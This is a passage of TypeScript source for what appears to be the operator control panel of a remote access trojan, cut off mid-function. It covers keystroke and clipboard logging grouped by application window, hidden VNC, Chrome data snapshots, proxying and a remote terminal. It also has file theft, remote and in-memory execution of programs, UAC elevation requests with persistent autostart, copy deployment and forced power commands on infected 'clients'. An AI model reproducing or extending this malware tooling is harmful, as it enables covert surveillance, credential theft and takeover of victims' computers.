      fmListing = data.listing;
      fmPath = data.listing.path;
      fmLastListingAt = data.listing.updatedAt;
      fmPendingList = false;
      fmLoading = false;
    }
  }
  await loadRunCommands(clientId);
  if (activeTab !== "files") return;
  const fp = [
    fmListing?.updatedAt ?? 0,
    fmListing?.path ?? "",
    fmListing?.entries?.length ?? 0,
    fmTransfers.map((t) => `${t.id}:${t.status}`).join(","),
    fmRuns.map((r) => `${r.id}:${r.status}`).join(","),
    fmLoading ? 1 : 0,
  ].join("|");
  if (fp === fsUiFp) return;
  fsUiFp = fp;
  renderFiles();
}

async function loadRunCommands(clientId: string): Promise<void> {
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(clientId)}/commands`);
    if (!res.ok) return;
    const data = (await res.json()) as { commands: TcCommand[] };
    fmRuns = (data.commands ?? []).filter((c) => c.type === "fs_run" || c.type === "fs_run_mem").slice(0, 12);
  } catch {
    /* ignore */
  }
}

function formatUptime(sec: number | undefined): string {
  const s = Math.max(0, Math.floor(Number(sec) || 0));
  if (s < 60) return `${s}s`;
  if (s < 3600) return `${Math.floor(s / 60)}m ${s % 60}s`;
  const h = Math.floor(s / 3600);
  const m = Math.floor((s % 3600) / 60);
  return `${h}h ${m}m`;
}

function formatIdle(sec: number | undefined): string {
  const s = Math.max(0, Math.floor(Number(sec) || 0));
  if (s < 5) return "active now";
  if (s < 60) return `idle ${s}s`;
  if (s < 3600) return `idle ${Math.floor(s / 60)}m`;
  return `idle ${Math.floor(s / 3600)}h`;
}

function showOnlyPanel(tab: TabId | null): void {
  for (const name of TAB_ORDER) {
    const el = document.getElementById(TAB_PANEL[name]);
    if (!el) continue;
    if (floatWins.has(name)) {
      el.hidden = false;
      continue;
    }
    el.hidden = tab === null ? true : name !== tab;
  }
  const empty = document.getElementById("detail-empty");
  if (empty) {
    empty.hidden = !(tab !== null && floatWins.has(tab));
  }
  const popBtn = document.getElementById("detail-pop");
  if (popBtn) {
    popBtn.hidden = !selectedId || !tab || floatWins.has(tab);
  }
  syncNavFloating();
  renderDock();
}

function syncNavFloating(): void {
  document.querySelectorAll<HTMLElement>(".tc-nav__item").forEach((item) => {
    const tab = item.querySelector<HTMLElement>(".tc-nav__btn")?.dataset.tab as TabId | undefined;
    item.classList.toggle("is-floating", !!tab && floatWins.has(tab));
  });
}

function pickDockedTab(): TabId {
  for (const t of TAB_ORDER) {
    if (!floatWins.has(t)) return t;
  }
  return "keyboard";
}

function focusFloatWin(tab: TabId): void {
  const fw = floatWins.get(tab);
  if (!fw) return;
  winZ += 1;
  fw.el.style.zIndex = String(winZ);
  document.querySelectorAll(".tc-win").forEach((w) => w.classList.remove("is-active"));
  fw.el.classList.add("is-active");
  renderDock();
}

function bindWinDrag(win: HTMLElement, head: HTMLElement): void {
  let ox = 0;
  let oy = 0;
  let sx = 0;
  let sy = 0;
  let dragging = false;
  head.addEventListener("pointerdown", (e) => {
    if ((e.target as HTMLElement).closest("button")) return;
    dragging = true;
    const rect = win.getBoundingClientRect();
    ox = rect.left;
    oy = rect.top;
    sx = e.clientX;
    sy = e.clientY;
    head.setPointerCapture(e.pointerId);
    focusFloatWin((win.dataset.tab as TabId) || "keyboard");
  });
  head.addEventListener("pointermove", (e) => {
    if (!dragging) return;
    const nx = Math.max(0, Math.min(window.innerWidth - 80, ox + (e.clientX - sx)));
    const ny = Math.max(0, Math.min(window.innerHeight - 40, oy + (e.clientY - sy)));
    win.style.left = `${nx}px`;
    win.style.top = `${ny}px`;
  });
  head.addEventListener("pointerup", () => {
    dragging = false;
  });
}

function openFloatWindow(tab: TabId): void {
  if (!selectedId) return;
  if (floatWins.has(tab)) {
    focusFloatWin(tab);
    return;
  }
  const panel = document.getElementById(TAB_PANEL[tab]);
  const host = document.getElementById("tc-windows");
  if (!panel || !host) return;

  const offset = 36 + floatWins.size * 28;
  const win = document.createElement("div");
  win.className = "tc-win box";
  win.dataset.tab = tab;
  win.style.left = `${Math.min(120 + offset, window.innerWidth - 400)}px`;
  win.style.top = `${Math.min(80 + offset, window.innerHeight - 320)}px`;
  win.innerHTML = `<div class="tc-win__head">
      <span class="tc-win__title">${esc(TAB_LABELS[tab])} · ${esc(clientLabel(selectedClient()!) || selectedId)}</span>
      <span class="tc-win__actions">
        <button type="button" class="btn btn--ghost btn--sm" data-win-dock>Dock</button>
        <button type="button" class="btn btn--ghost btn--sm" data-win-close>✕</button>
      </span>
    </div>
    <div class="tc-win__body"></div>`;
  const body = win.querySelector(".tc-win__body")!;
  body.appendChild(panel);
  panel.hidden = false;
  host.appendChild(win);
  floatWins.set(tab, { tab, el: win });

  const head = win.querySelector<HTMLElement>(".tc-win__head")!;
  bindWinDrag(win, head);
  win.addEventListener("mousedown", () => focusFloatWin(tab));
  win.querySelector("[data-win-close]")?.addEventListener("click", () => closeFloatWindow(tab));
  win.querySelector("[data-win-dock]")?.addEventListener("click", () => closeFloatWindow(tab, true));

  if (activeTab === tab) {
    activeTab = pickDockedTab();
  }
  focusFloatWin(tab);
  renderShell();
}

function closeFloatWindow(tab: TabId, focusMain = false): void {
  const fw = floatWins.get(tab);
  if (!fw) return;
  const panel = document.getElementById(TAB_PANEL[tab]);
  const detail = document.querySelector(".tc-detail");
  if (panel && detail) {
    detail.appendChild(panel);
  }
  fw.el.remove();
  floatWins.delete(tab);
  if (focusMain || !TAB_ORDER.some((t) => !floatWins.has(t) && t === activeTab)) {
    activeTab = tab;
  }
  renderShell();
}

function renderDock(): void {
  const dock = document.getElementById("tc-dock");
  if (!dock) return;
  if (!floatWins.size) {
    dock.hidden = true;
    dock.innerHTML = "";
    return;
  }
  dock.hidden = false;
  dock.innerHTML = [...floatWins.values()]
    .map(
      (fw) => `<button type="button" class="tc-dock__btn ${fw.el.classList.contains("is-active") ? "is-active" : ""}" data-dock="${fw.tab}">
        ${esc(TAB_LABELS[fw.tab])}
        <span class="tc-dock__x" data-dock-close="${fw.tab}" title="Close">✕</span>
      </button>`
    )
    .join("");
  dock.querySelectorAll<HTMLElement>("[data-dock]").forEach((btn) => {
    btn.addEventListener("click", (e) => {
      if ((e.target as HTMLElement).closest("[data-dock-close]")) return;
      focusFloatWin(btn.dataset.dock as TabId);
    });
  });
  dock.querySelectorAll<HTMLElement>("[data-dock-close]").forEach((btn) => {
    btn.addEventListener("click", (e) => {
      e.stopPropagation();
      closeFloatWindow(btn.dataset.dockClose as TabId);
    });
  });
}

function closeAllFloatWindows(): void {
  for (const tab of [...floatWins.keys()]) {
    const fw = floatWins.get(tab);
    const panel = document.getElementById(TAB_PANEL[tab]);
    const detail = document.querySelector(".tc-detail");
    if (panel && detail) detail.appendChild(panel);
    fw?.el.remove();
    floatWins.delete(tab);
  }
  renderDock();
}

function renderShell(): void {
  const c = selectedClient();
  const nav = $("tc-nav");
  const title = $("detail-title");
  const meta = $("detail-meta");

  if (!c || !selectedId) {
    nav.hidden = true;
    title.textContent = "SELECT CLIENT";
    meta.innerHTML = `<div class="empty">Select a client</div>`;
    closeAllFloatWindows();
    showOnlyPanel(null);
    $("events-panel").innerHTML = `<div class="empty">Select a client to open a feature from the menu above.</div>`;
    $("events-panel").hidden = false;
    stopSsViewers();
    ssUiBuilt = false;
    const pop = document.getElementById("detail-pop");
    if (pop) pop.hidden = true;
    return;
  }

  nav.hidden = false;
  title.textContent = clientLabel(c).toUpperCase();
  // Keep main tab on a docked panel
  if (floatWins.has(activeTab)) {
    activeTab = pickDockedTab();
  }
  nav.querySelectorAll<HTMLElement>(".tc-nav__btn").forEach((btn) => {
    btn.classList.toggle("active", btn.dataset.tab === activeTab);
  });
  // Refresh floating window titles
  for (const [tab, fw] of floatWins) {
    const t = fw.el.querySelector(".tc-win__title");
    if (t) t.textContent = `${TAB_LABELS[tab]} · ${clientLabel(c)}`;
  }

  const profileMissing = !(c.hostname || "").trim() && !(c.username || "").trim() && !(c.osName || "").trim();
  const fg = (c.fgWindow || "").trim() || "—";
  const fgProc = (c.fgProcess || "").trim();
  meta.innerHTML = `<div class="tc-meta">
    <div class="tc-meta__block">
      <h3>User</h3>
      ${profileMissing ? `<div class="muted">Waiting for agent profile…</div>` : ""}
      <div class="tc-meta__row"><span class="muted">Name</span><span>${esc(c.username || "—")}</span></div>
      <div class="tc-meta__row"><span class="muted">Host</span><span>${esc(c.hostname || "—")}</span></div>
      <div class="tc-meta__row"><span class="muted">OS</span><span>${esc([c.osName, c.osArch].filter(Boolean).join(" ") || "—")}</span></div>
      <div class="tc-meta__row"><span class="muted">IP</span><span>${esc(c.localIp || "—")} <span class="muted">/ ${esc(c.remoteIp || "—")}</span></span></div>
      <div class="tc-meta__row"><span class="muted">CPU/RAM</span><span>${c.processors || "—"} · ${c.totalMemoryMb || "—"} MB</span></div>
      <div class="tc-meta__row"><span class="muted">Rights</span><span>${c.elevated ? '<span class="tc-badge tc-badge--admin">Administrator</span>' : "User"}</span></div>
    </div>
    <div class="tc-meta__block">
      <h3>Active window</h3>
      <div class="tc-meta__fg">${esc(fg)}</div>
      ${fgProc ? `<div class="muted">${esc(fgProc)}.exe</div>` : ""}
      <div class="tc-meta__row"><span class="muted">Input</span><span>${esc(formatIdle(c.idleSec))}</span></div>
      <div class="tc-meta__row"><span class="muted">Uptime</span><span>${esc(formatUptime(c.uptimeSec))}</span></div>
    </div>
    <div class="tc-meta__block">
      <h3>Activity (1h)</h3>
      <div class="tc-meta__stats">
        <div class="tc-meta__stat"><b>${c.keysLastHour ?? 0}</b><span>typed</span></div>
        <div class="tc-meta__stat"><b>${c.clipLastHour ?? 0}</b><span>clipboard</span></div>
        <div class="tc-meta__stat"><b>${c.cmdsLastHour ?? 0}</b><span>lines</span></div>
        <div class="tc-meta__stat"><b>${c.live ? "ON" : "OFF"}</b><span>status</span></div>
      </div>
    </div>
    <div class="tc-meta__block">
      <h3>Power</h3>
      <div class="tc-meta__power">
        <button type="button" class="btn btn--ghost btn--sm" id="btn-lock" ${c.live ? "" : "disabled"}>Lock</button>
        <button type="button" class="btn btn--ghost btn--sm" id="btn-logoff" ${c.live ? "" : "disabled"}>Log off</button>
        <button type="button" class="btn btn--ghost btn--sm" id="btn-sleep" ${c.live ? "" : "disabled"}>Sleep</button>
        <button type="button" class="btn btn--ghost btn--sm" id="btn-abort" ${c.live ? "" : "disabled"}>Abort</button>
        <button type="button" class="btn btn--ghost btn--sm btn--warn" id="btn-reboot" ${c.live ? "" : "disabled"}>Restart</button>
        <button type="button" class="btn btn--ghost btn--sm btn--danger" id="btn-shutdown" ${c.live ? "" : "disabled"}>Shut down</button>
      </div>
    </div>
    <div class="tc-meta__actions">
      <button type="button" class="btn btn--run btn--sm" id="btn-elevate">${c.elevated ? "Save admin autostart" : "Request admin rights"}</button>
      <button type="button" class="btn btn--ghost btn--sm" id="btn-deploy">Deploy copy</button>
      <button type="button" class="btn btn--ghost btn--sm" id="btn-rm-autostart">Remove autostart</button>
      <button type="button" class="btn btn--ghost btn--sm" id="btn-del-client">Delete client</button>
      <div class="muted" style="font-size:.65rem;word-break:break-all">ID ${esc(c.clientId)}</div>
    </div>
  </div>`;

  bindMetaActions(c);
  showOnlyPanel(activeTab);

  const paintTab = (tab: TabId) => {
    if (tab === "keyboard") renderKeyboard();
    else if (tab === "files") {
      renderFiles();
      if (!fmListing && !fmLoading) void requestList(fmPath || c.userHome || "C:\\");
    } else if (tab === "logs") {
      renderDevLogs();
      void loadDevLogs(selectedId!);
    } else if (tab === "terminal") {
      renderTerminal();
      void pollTerminalResults();
    } else if (tab === "tasks") {
      renderTasks();
      void loadProcesses(selectedId!, !procSnapshot);
    }     else if (tab === "chrome") {
      renderChrome();
      void loadChromeSnapshot(selectedId!, !chromeSnapshot);
    } else if (tab === "proxy") {
      renderProxy();
      void loadProxySession(true);
    } else if (tab === "screen") {
      if (!ssUiBuilt || !document.getElementById("ss-canvas")) renderScreen();
      else patchSsUi();
      void loadSsState(selectedId!, true);
      startSsViewers();
    } else if (tab === "hvnc") {
      if (!hvncUiBuilt || !document.getElementById("hvnc-canvas")) renderHvnc();
      else patchHvncUi();
      void loadHvncState(selectedId!, true);
      startHvncViewers();
    }
  };

  // Stop media (+ agent stream) when neither main nor a float window needs it
  if (!tabLive("screen")) {
    if (ssSession?.active) void requestSsStop({ silent: true });
    else stopSsViewers();
  }
  if (!tabLive("hvnc")) {
    if (hvncSession?.active) void requestHvncStop({ silent: true });
    else stopHvncViewers();
  }

  paintTab(activeTab);
  for (const tab of floatWins.keys()) {
    if (tab !== activeTab) paintTab(tab);
  }
}

function bindMetaActions(c: TcClient): void {
  $("btn-del-client")?.addEventListener("click", async () => {
    if (!selectedId) return;
    const ok = await confirmModal(
      "Delete client?",
      `Remove <b>${esc(clientLabel(c))}</b> and all of its events?`,
      "Delete"
    );
    if (!ok) return;
    try {
      const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}`, { method: "DELETE" });
      const data = (await res.json()) as { ok: boolean; error?: string };
      if (!data.ok) throw new Error(data.error || `Server ${res.status}`);
      selectedId = null;
      events = [];
      toast("Client deleted", "success");
      await loadClients();
      renderShell();
    } catch (err) {
      toast("Delete failed", "error", (err as Error).message);
    }
  });

  $("btn-rm-autostart")?.addEventListener("click", async () => {
    if (!selectedId) return;
    const ok = await confirmModal(
      "Remove autostart?",
      `Queue autostart removal on <b>${esc(clientLabel(c))}</b>?`,
      "Queue"
    );
    if (!ok) return;
    try {
      const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}/commands`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ type: "remove_autostart" }),
      });
      const data = (await res.json()) as { ok: boolean; error?: string };
      if (!data.ok) throw new Error(data.error || `Server ${res.status}`);
      toast("Autostart removal queued", "success");
    } catch (err) {
      toast("Queue failed", "error", (err as Error).message);
    }
  });

  $("btn-deploy")?.addEventListener("click", () => void showDeployModal(c));

  $("btn-elevate")?.addEventListener("click", async () => {
    if (!selectedId) return;
    const persist = true;
    const ok = await confirmModal(
      c.elevated ? "Save admin autostart?" : "Request administrator?",
      c.elevated
        ? `Save elevated Task Scheduler autostart on <b>${esc(clientLabel(c))}</b>?`
        : `Show UAC on <b>${esc(clientLabel(c))}</b> and save admin rights after accept?`,
      c.elevated ? "Save" : "Request"
    );
    if (!ok) return;
    try {
      const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}/commands`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ type: "elevate_admin", addAutostart: persist }),
      });
      const data = (await res.json()) as { ok: boolean; error?: string };
      if (!data.ok) throw new Error(data.error || `Server ${res.status}`);
      toast(c.elevated ? "Save admin queued" : "Elevation queued — accept UAC on PC", "success");
    } catch (err) {
      toast("Elevate failed", "error", (err as Error).message);
    }
  });

  const bindPower = (
    id: string,
    action: string,
    title: string,
    bodyHtml: string,
    confirmLabel: string
  ) => {
    $(id)?.addEventListener("click", async () => {
      if (!selectedId) return;
      const ok = await confirmModal(title, bodyHtml, confirmLabel);
      if (!ok) return;
      try {
        const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}/commands`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ type: "host_power", targetPath: action }),
        });
        const data = (await res.json()) as { ok: boolean; error?: string };
        if (!data.ok) throw new Error(data.error || `Server ${res.status}`);
        toast(`${action} queued`, "success");
      } catch (err) {
        toast("Power command failed", "error", (err as Error).message);
      }
    });
  };

  bindPower("btn-lock", "lock", "Lock workstation?", `Lock screen on <b>${esc(clientLabel(c))}</b>?`, "Lock");
  bindPower("btn-logoff", "logoff", "Log off?", `Sign out the current user on <b>${esc(clientLabel(c))}</b>?`, "Log off");
  bindPower("btn-sleep", "sleep", "Sleep?", `Put <b>${esc(clientLabel(c))}</b> to sleep?`, "Sleep");
  bindPower("btn-abort", "abort", "Abort shutdown?", `Cancel a pending shutdown/restart on <b>${esc(clientLabel(c))}</b>?`, "Abort");
  bindPower(
    "btn-reboot",
    "reboot",
    "Restart PC?",
    `Force restart <b>${esc(clientLabel(c))}</b> now? Unsaved work may be lost.`,
    "Restart"
  );
  bindPower(
    "btn-shutdown",
    "shutdown",
    "Shut down PC?",
    `Force shut down <b>${esc(clientLabel(c))}</b> now? Unsaved work may be lost.`,
    "Shut down"
  );
}

type KbKind = "keys" | "cmd" | "copy" | "cut" | "paste";
type KbFilter = "all" | "type" | "clip";

type KbBlock = {
  type: KbKind;
  content: string;
  start: number;
  end: number;
  parts: number;
  window: string;
  process: string;
  appKey: string;
};

type KbSession = {
  appKey: string;
  process: string;
  window: string;
  start: number;
  end: number;
  blocks: KbBlock[];
};

/** Agent noise that older builds stored as type=cmd. */
const KB_AGENT_NOISE =
  /^(screenshare:|hvnc\b|elevate:|power:|term\[|proc:|chrome:|run:|mem:|deployed|uploaded|saved|autostart|fs_)/i;

let kbFilter: KbFilter = "all";
let kbSelectedApp: string | null = null; // null = all visible apps
const kbHiddenApps = new Map<string, Set<string>>(); // clientId → appKeys

function kbHiddenSet(clientId: string): Set<string> {
  let s = kbHiddenApps.get(clientId);
  if (!s) {
    s = new Set();
    try {
      const raw = localStorage.getItem(`tc-kb-hidden:${clientId}`);
      if (raw) {
        const arr = JSON.parse(raw) as string[];
        if (Array.isArray(arr)) arr.forEach((k) => s!.add(String(k)));
      }
    } catch {
      /* ignore */
    }
    kbHiddenApps.set(clientId, s);
  }
  return s;
}

function kbPersistHidden(clientId: string): void {
  const s = kbHiddenSet(clientId);
  try {
    localStorage.setItem(`tc-kb-hidden:${clientId}`, JSON.stringify([...s]));
  } catch {
    /* ignore */
  }
}

function kbAppKey(process: string, window: string): string {
  const p = (process || "").trim().toLowerCase().replace(/\.exe$/i, "");
  if (p) return p;
  const w = (window || "").trim().toLowerCase();
  if (w) return w.slice(0, 80);
  return "unknown";
}

function kbAppLabel(process: string, window: string): string {
  const p = (process || "").trim().replace(/\.exe$/i, "");
  if (p) return p;
  const w = (window || "").trim();
  return w || "Unknown";
}

function isUserKeyboardEvent(e: TcEvent): boolean {
  const t = (e.type || "").toLowerCase();
  if (t === "sys") return false;
  if (t === "keys" || t === "copy" || t === "cut" || t === "paste") return true;
  if (t === "cmd") {
    const c = (e.content || "").trim();
    if (!c || KB_AGENT_NOISE.test(c)) return false;
    return true;
  }
  return false;
}

/** User typing + clipboard only, grouped into window sessions. */
function buildKeyboardSessions(raw: TcEvent[]): KbSession[] {
  const filtered = raw.filter(isUserKeyboardEvent);
  const chrono = [...filtered].reverse(); // oldest → newest
  const sessions: KbSession[] = [];
  const GAP_KEYS_MS = 90_000;
  const GAP_SESSION_MS = 120_000;

  for (const e of chrono) {
    const type = (e.type || "").toLowerCase() as KbKind;
    const window = (e.window || "").trim();
    const process = (e.process || "").trim().replace(/\.exe$/i, "");
    const appKey = kbAppKey(process, window);
    let sess = sessions[sessions.length - 1];
    const needNewSession =
      !sess ||
      sess.appKey !== appKey ||
      (window && sess.window && window !== sess.window) ||
      e.timestamp - sess.end > GAP_SESSION_MS;

    if (needNewSession) {
      sess = {
        appKey,
        process,
        window,
        start: e.timestamp,
        end: e.timestamp,
        blocks: [],
      };
      sessions.push(sess);
    }

    const last = sess.blocks[sess.blocks.length - 1];
    if (
      type === "keys" &&
      last &&
      last.type === "keys" &&
      last.appKey === appKey &&
      e.timestamp - last.end <= GAP_KEYS_MS
    ) {
      last.content += e.content || "";
      last.end = e.timestamp;
      last.parts += 1;
      if (window && !last.window) last.window = window;
      sess.end = e.timestamp;
      continue;
    }
    if (
      (type === "copy" || type === "cut" || type === "paste") &&
      last &&
      last.type === type &&
      last.content === (e.content || "") &&
      e.timestamp - last.end <= 5_000
    ) {
      last.end = e.timestamp;
      last.parts += 1;
      sess.end = e.timestamp;
      continue;
    }

    sess.blocks.push({
      type,
      content: e.content || "",
      start: e.timestamp,
      end: e.timestamp,
      parts: 1,
      window,
      process,
      appKey,
    });
    sess.end = e.timestamp;
    if (window) sess.window = window;
    if (process) sess.process = process;
  }

  return sessions.reverse(); // newest session first
}

function kbTypeLabel(t: string, parts: number): string {
  if (t === "keys") return parts > 1 ? `Typed · ${parts}` : "Typed";
  if (t === "cmd") return "Enter";
  if (t === "copy") return "Copy";
  if (t === "cut") return "Cut";
  if (t === "paste") return "Paste";
  return t.toUpperCase();
}

function renderKeyboard(): void {
  const panel = $("events-panel");
  if (!selectedId) {
    panel.innerHTML = `<div class="empty">Select a client.</div>`;
    return;
  }

  const sessions = buildKeyboardSessions(events);
  const hidden = kbHiddenSet(selectedId);

  // App stats from all user sessions
  const appStats = new Map<string, { label: string; process: string; window: string; count: number; last: number }>();
  for (const s of sessions) {
    const cur = appStats.get(s.appKey) || {
      label: kbAppLabel(s.process, s.window),
      process: s.process,
      window: s.window,
      count: 0,
      last: 0,
    };
    cur.count += s.blocks.length;
    cur.last = Math.max(cur.last, s.end);
    if (s.window) cur.window = s.window;
    if (s.process) {
      cur.process = s.process;
      cur.label = kbAppLabel(s.process, s.window);
    }
    appStats.set(s.appKey, cur);
  }
  const apps = [...appStats.entries()].sort((a, b) => b[1].last - a[1].last);

  if (kbSelectedApp && !appStats.has(kbSelectedApp)) kbSelectedApp = null;

  const matchFilter = (b: KbBlock) => {
    if (kbFilter === "type") return b.type === "keys" || b.type === "cmd";
    if (kbFilter === "clip") return b.type === "copy" || b.type === "cut" || b.type === "paste";
    return true;
  };

  const visibleSessions = sessions
    .filter((s) => !hidden.has(s.appKey))
    .filter((s) => !kbSelectedApp || s.appKey === kbSelectedApp)
    .map((s) => ({ ...s, blocks: s.blocks.filter(matchFilter) }))
    .filter((s) => s.blocks.length > 0);

  const totalBlocks = visibleSessions.reduce((n, s) => n + s.blocks.length, 0);

  const appsHtml = apps.length
    ? apps
        .map(([key, a]) => {
          const isHidden = hidden.has(key);
          const isActive = kbSelectedApp === key;
          return `<button type="button" class="tc-kb-app${isActive ? " is-active" : ""}${isHidden ? " is-hidden" : ""}" data-kb-app="${esc(key)}" title="${esc(a.window || a.label)}">
            <span class="tc-kb-app__name trunc">${esc(a.label)}</span>
            <span class="tc-kb-app__count muted">${a.count}</span>
            <span class="tc-kb-app__eye" data-kb-hide="${esc(key)}" title="${isHidden ? "Show" : "Hide"}">${isHidden ? "○" : "●"}</span>
          </button>`;
        })
        .join("")
    : `<div class="muted tc-kb-apps__empty">No apps yet</div>`;

  const feedHtml = !sessions.length
    ? `<div class="empty">No typing / clipboard activity yet.</div>`
    : !visibleSessions.length
      ? `<div class="empty">Nothing to show — unhide an app or change the filter.</div>`
      : visibleSessions
          .map((s) => {
            const title = s.window || kbAppLabel(s.process, s.window);
            const sub = s.process
              ? `${s.process}.exe`
              : "";
            const timeRange =
              s.start === s.end
                ? fmtTime(s.end)
                : `${fmtTime(s.start)} – ${fmtTime(s.end).split(" ").pop() ?? ""}`;
            const rows = s.blocks
              .map((b) => {
                const time =
                  b.start === b.end
                    ? fmtTime(b.end).split(" ").pop() ?? fmtTime(b.end)
                    : `${fmtTime(b.start).split(" ").pop() ?? ""} – ${fmtTime(b.end).split(" ").pop() ?? ""}`;
                return `<article class="tc-ev tc-ev--${esc(b.type)}">
                  <div class="tc-ev__meta">
                    <span class="tc-ev__t muted">${esc(time)}</span>
                    <span class="tc-ev__type">${esc(kbTypeLabel(b.type, b.parts))}</span>
                  </div>
                  <div class="tc-ev__c mono">${esc(b.content)}</div>
                </article>`;
              })
              .join("");
            return `<section class="tc-kb-session">
              <header class="tc-kb-session__head">
                <div class="tc-kb-session__titles">
                  <div class="tc-kb-session__win trunc" title="${esc(title)}">${esc(title)}</div>
                  ${sub ? `<div class="tc-kb-session__proc muted trunc">${esc(sub)}</div>` : ""}
                </div>
                <div class="tc-kb-session__time muted">${esc(timeRange)}</div>
              </header>
              <div class="tc-kb-session__body">${rows}</div>
            </section>`;
          })
          .join("");

  panel.innerHTML = `<div class="tc-kb">
    <aside class="tc-kb__side">
      <div class="tc-kb__filters">
        <button type="button" class="tc-kb-chip${kbFilter === "all" ? " is-on" : ""}" data-kb-filter="all">All</button>
        <button type="button" class="tc-kb-chip${kbFilter === "type" ? " is-on" : ""}" data-kb-filter="type">Typing</button>
        <button type="button" class="tc-kb-chip${kbFilter === "clip" ? " is-on" : ""}" data-kb-filter="clip">Clipboard</button>
      </div>
      <div class="tc-kb__side-head">
        <span>Apps</span>
        ${
          kbSelectedApp
            ? `<button type="button" class="tc-kb-link" data-kb-app-all>Show all</button>`
            : ""
        }
      </div>
      <div class="tc-kb-apps">${appsHtml}</div>
    </aside>
    <div class="tc-kb__main">
      <div class="tc-ev-toolbar muted">${totalBlocks} entries · typing &amp; clipboard only · by window</div>
      <div class="tc-kb__feed">${feedHtml}</div>
    </div>
  </div>`;

  panel.querySelectorAll<HTMLElement>("[data-kb-filter]").forEach((btn) => {
    btn.addEventListener("click", () => {
      kbFilter = (btn.dataset.kbFilter as KbFilter) || "all";
      renderKeyboard();
    });
  });
  panel.querySelector<HTMLElement>("[data-kb-app-all]")?.addEventListener("click", () => {
    kbSelectedApp = null;
    renderKeyboard();
  });
  panel.querySelectorAll<HTMLElement>("[data-kb-app]").forEach((btn) => {
    btn.addEventListener("click", (ev) => {
      if ((ev.target as HTMLElement).closest("[data-kb-hide]")) return;
      const key = btn.dataset.kbApp || "";
      kbSelectedApp = kbSelectedApp === key ? null : key;
      renderKeyboard();
    });
  });
  panel.querySelectorAll<HTMLElement>("[data-kb-hide]").forEach((btn) => {
    btn.addEventListener("click", (ev) => {
      ev.stopPropagation();
      const key = btn.dataset.kbHide || "";
      if (!key || !selectedId) return;
      const set = kbHiddenSet(selectedId);
      if (set.has(key)) set.delete(key);
      else set.add(key);
      if (kbSelectedApp === key) kbSelectedApp = null;
      kbPersistHidden(selectedId);
      renderKeyboard();
    });
  });
}

function crumbs(path: string): string {
  if (!path) return "";
  const parts = path.replace(/\//g, "\\").split("\\").filter(Boolean);
  const nodes: string[] = [];
  let acc = "";
  if (/^[A-Za-z]:/.test(path)) {
    acc = parts[0] + "\\";
    nodes.push(`<button type="button" class="fm-crumb" data-path="${esc(acc)}">${esc(parts[0])}</button>`);
    for (let i = 1; i < parts.length; i++) {
      acc = acc.replace(/\\+$/, "") + "\\" + parts[i];
      nodes.push(`<button type="button" class="fm-crumb" data-path="${esc(acc)}">${esc(parts[i])}</button>`);
    }
  } else {
    for (const p of parts) {
      acc = acc ? acc + "\\" + p : p;
      nodes.push(`<button type="button" class="fm-crumb" data-path="${esc(acc)}">${esc(p)}</button>`);
    }
  }
  return nodes.join(`<span class="fm-crumb-sep muted">/</span>`);
}

function renderFiles(): void {
  const panel = $("files-panel");
  const c = selectedClient();
  if (!selectedId || !c) {
    panel.innerHTML = `<div class="empty">Select a client.</div>`;
    return;
  }

  const offline = !c.live;
  const entries = fmListing?.entries ?? [];
  const err = fmListing?.error;

  const transfersHtml = fmTransfers.length
    ? `<div class="fm-transfers">
        <div class="fm-transfers__title">Transfers</div>
        ${fmTransfers
          .slice(0, 8)
          .map((t) => {
            const canDl = t.direction === "from_client" && (t.status === "ready" || t.status === "consumed");
            return `<div class="fm-tr">
              <span class="fm-tr__dir">${t.direction === "from_client" ? "↓" : "↑"}</span>
              <span class="fm-tr__name trunc mono" title="${esc(t.remotePath)}">${esc(t.fileName)}</span>
              <span class="muted">${esc(fmtSize(t.size))}</span>
              <span class="fm-tr__st">${esc(t.status)}</span>
              ${
                canDl
                  ? `<button type="button" class="btn btn--ghost btn--sm" data-dl-transfer="${esc(t.id)}">Save</button>`
                  : ""
              }
            </div>`;
          })
          .join("")}
      </div>`
    : "";

  const runsHtml = fmRuns.length
    ? `<div class="fm-transfers">
        <div class="fm-transfers__title">Run status</div>
        ${fmRuns
          .map((r) => {
            const st =
              r.status === "done" ? "ok" : r.status === "failed" ? "fail" : r.status === "running" ? "run" : "wait";
            const name = (r.targetPath || "").split(/[\\/]/).pop() || r.targetPath || r.id;
            return `<div class="fm-tr fm-tr--${st}">
              <span class="fm-tr__dir">▶</span>
              <span class="fm-tr__name trunc mono" title="${esc(r.targetPath || "")}">${esc(name)}</span>
              <span class="fm-tr__st">${esc(r.status)}</span>
              <span class="muted trunc" title="${esc(r.result || "")}">${esc(r.result || "…")}</span>
              <span class="muted">${timeAgo(r.completedAt || r.createdAt)}</span>
            </div>`;
          })
          .join("")}
      </div>`
    : "";

  const rows = entries
    .map((e) => {
      const kind = e.isDir ? "DIR" : e.extension ? e.extension.toUpperCase() : "FILE";
      const icon = e.isDir ? "📁" : isRunnable(e) ? "⚙" : "📄";
      let actions = "";
      if (e.isDir) {
        actions = `<button type="button" class="btn btn--ghost btn--sm" data-open="${esc(e.path)}">Open</button>`;
      } else {
        actions = `<button type="button" class="btn btn--ghost btn--sm" data-get="${esc(e.path)}">Download</button>`;
        if (isRunnable(e) && !offline) {
          actions += ` <button type="button" class="btn btn--run btn--sm" data-run="${esc(e.path)}">Run</button>`;
          actions += ` <button type="button" class="btn btn--ghost btn--sm" data-run-wait="${esc(e.path)}" title="Wait for exit code">Run+wait</button>`;
        }
      }
      return `<div class="fm-row ${e.isDir ? "fm-row--dir" : ""}" data-path="${esc(e.path)}" data-dir="${e.isDir ? "1" : "0"}" role="row">
        <div class="fm-name" role="cell"><span class="fm-ico">${icon}</span><span class="trunc" title="${esc(e.path)}">${esc(e.name)}</span></div>
        <div class="fm-type muted" role="cell">${esc(kind)}</div>
        <div class="fm-size muted" role="cell">${e.isDir ? "—" : esc(fmtSize(e.size))}</div>
        <div class="fm-mod muted" role="cell">${e.modified ? esc(fmtTime(e.modified)) : "—"}</div>
        <div class="fm-actions" role="cell">${actions}</div>
      </div>`;
    })
    .join("");

  panel.innerHTML = `
    <div class="fm">
      <div class="fm-toolbar">
